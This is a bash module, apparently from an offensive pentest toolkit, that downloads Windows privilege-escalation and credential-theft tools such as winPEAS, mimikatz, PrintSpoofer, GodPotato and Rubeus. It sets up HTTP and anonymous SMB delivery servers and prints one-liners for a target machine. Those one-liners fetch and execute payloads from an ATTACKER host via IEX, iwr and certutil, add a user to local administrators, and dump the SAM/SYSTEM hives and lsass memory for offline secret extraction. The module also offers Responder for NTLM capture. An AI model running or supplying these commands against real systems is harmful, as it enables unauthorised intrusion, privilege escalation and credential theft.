# shellcheck shell=bash
# privesc-win.sh — stage Windows PrivEsc payloads + spin up a quick HTTP/SMB server for delivery.
#
# Flow:
#   1. Fetch the latest release binaries into payloads/privesc/ (idempotent, uses curl -L)
#   2. Print copy/paste one-liners for IEX / certutil / smbclient GET / Invoke-WebRequest
#   3. Spin up:
#        - python3 -m http.server on $WR_LPORT
#        - impacket-smbserver SHARE on //<lhost>/SHARE  (anonymous)
#        - responder on tun0 for NTLM capture (OFF by default, use --responder)
#
# Local tools cheat sheet (what to run ON the Windows box after upload):
#   whoami /priv         — look for SeImpersonate, SeAssignPrimaryToken, SeBackup, SeDebug
#   .\winPEASx64.exe quiet notcolor
#   powershell -ep bypass -c "iex(iwr http://LHOST:PORT/PowerUp.ps1 -UseBasicParsing); Invoke-AllChecks"
#   .\SharpUp.exe audit
#   .\Seatbelt.exe -group=all -outputfile=C:\Temp\sb.txt
#   .\JAWS.ps1 -OutputFilename C:\Temp\jaws.txt
#   .\SigmaPotato.exe "cmd /c net localgroup administrators <you> /add"
#   .\PrintSpoofer64.exe -c "cmd.exe"
#   .\GodPotato.exe -cmd "cmd /c whoami"
#   .\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
run() {
  local pd="$WR_HOME/payloads/privesc-win"
  mkdir -p "$pd"

  # Try to make sure we have the big-ticket binaries locally. These URLs are the common
  # upstream release downloads — change as needed.
  declare -A DL
  DL[winPEASx64.exe]="https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx64.exe"
  DL[winPEASx86.exe]="https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx86.exe"
  DL[winPEASany.exe]="https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASany.exe"
  DL[winPEAS.bat]="https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEAS.bat"
  DL[winPEAS.ps1]="https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEAS.ps1"
  DL[PowerUp.ps1]="https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1"
  DL[PowerView.ps1]="https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1"
  DL[Invoke-Mimikatz.ps1]="https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1"
  DL[Invoke-PortScan.ps1]="https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/Invoke-Portscan.ps1"
  DL[JAWS.ps1]="https://raw.githubusercontent.com/411Hall/JAWS/master/jaws-enum.ps1"
  DL[PrintSpoofer64.exe]="https://github.com/itm4n/PrintSpoofer/releases/latest/download/PrintSpoofer64.exe"
  DL[PrintSpoofer32.exe]="https://github.com/itm4n/PrintSpoofer/releases/latest/download/PrintSpoofer32.exe"
  DL[GodPotato-NET4.exe]="https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET4.exe"
  DL[GodPotato-NET2.exe]="https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET2.exe"
  DL[SigmaPotato.exe]="https://github.com/tylerdotrar/SigmaPotato/releases/latest/download/SigmaPotato.exe"
  DL[RunasCs.exe]="https://github.com/antonioCoco/RunasCs/releases/latest/download/RunasCs.exe"
  DL[nc.exe]="https://github.com/int0x33/nc.exe/raw/master/nc64.exe"
  DL[chisel.exe]="https://github.com/jpillora/chisel/releases/latest/download/chisel_windows_amd64.gz"
  DL[plink.exe]="https://the.earth.li/~sgtatham/putty/latest/w64/plink.exe"
  DL[mimikatz.exe]="https://github.com/gentilkiwi/mimikatz/releases/latest/download/mimikatz_trunk.zip"
  DL[rubeus.exe]="https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Rubeus.exe"
  DL[sharphound.exe]="https://github.com/BloodHoundAD/SharpHound/releases/latest/download/SharpHound.exe"
  DL[sharpup.exe]="https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/SharpUp.exe"
  DL[seatbelt.exe]="https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Seatbelt.exe"
  DL[watson.exe]="https://github.com/rasta-mouse/Watson/releases/latest/download/Watson.exe"
  DL[accesschk.exe]="https://live.sysinternals.com/accesschk64.exe"
  DL[procdump.exe]="https://live.sysinternals.com/procdump64.exe"

  wr_sect "fetching missing privesc payloads to $pd  (resume-friendly)"
  for name in "${!DL[@]}"; do
    local dst="$pd/$name"
    if [[ -s "$dst" ]]; then
      wr_dim "✓ $name"
      continue
    fi
    if wr_have curl; then
      if curl -sL --max-time 45 -o "$dst.tmp" "${DL[$name]}" && [[ -s "$dst.tmp" ]]; then
        mv "$dst.tmp" "$dst"
        wr_ok "fetched $name"
      else
        rm -f "$dst.tmp"
        wr_warn "fetch failed: $name  (${DL[$name]})"
      fi
    fi
  done

  # ---- delivery servers ----
  wr_banner "delivery one-liners (lhost=${WR_LHOST:-<set --lhost>}:${WR_LPORT})"
  cat <<EON

# ---- serve payloads from this host ----
cd $pd
python3 -m http.server ${WR_LPORT}

# ---- or anonymous SMB share ----
impacket-smbserver SHARE $pd -smb2support      # Windows:   dir \\\\${WR_LHOST}\\SHARE

# ---- on the Windows target: fetch & run ----
powershell -ep bypass -c "iwr http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/winPEASx64.exe -o C:\\Users\\Public\\p.exe; C:\\Users\\Public\\p.exe quiet notcolor"
certutil -urlcache -split -f http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/winPEASx64.exe C:\\Users\\Public\\p.exe && C:\\Users\\Public\\p.exe
copy \\\\${WR_LHOST:-ATTACKER}\\SHARE\\winPEASx64.exe C:\\Users\\Public\\p.exe && C:\\Users\\Public\\p.exe
IEX(New-Object Net.WebClient).DownloadString('http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/PowerUp.ps1'); Invoke-AllChecks

# ---- SeImpersonate privesc flow ----
# upload PrintSpoofer64.exe, then:
.\\PrintSpoofer64.exe -i -c "cmd.exe"
# or GodPotato (works on recent builds)
.\\GodPotato-NET4.exe -cmd "cmd /c whoami"

# ---- credential grabbing (SYSTEM reqd) ----
reg save HKLM\\SAM C:\\Windows\\Temp\\SAM
reg save HKLM\\SYSTEM C:\\Windows\\Temp\\SYSTEM
# exfil → impacket-secretsdump -sam SAM -system SYSTEM LOCAL
procdump -ma lsass.exe C:\\Windows\\Temp\\lsass.dmp   # offline: pypykatz lsa minidump

# ---- bloodhound collector on-host ----
IEX(New-Object Net.WebClient).DownloadString('http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/SharpHound.exe'); # or sharphound.ps1
.\\SharpHound.exe -c All --zipfilename C:\\Windows\\Temp\\bh.zip

EON

  wr_report "privesc" "- payloads/ ready; see one-liners in privesc.log"
}
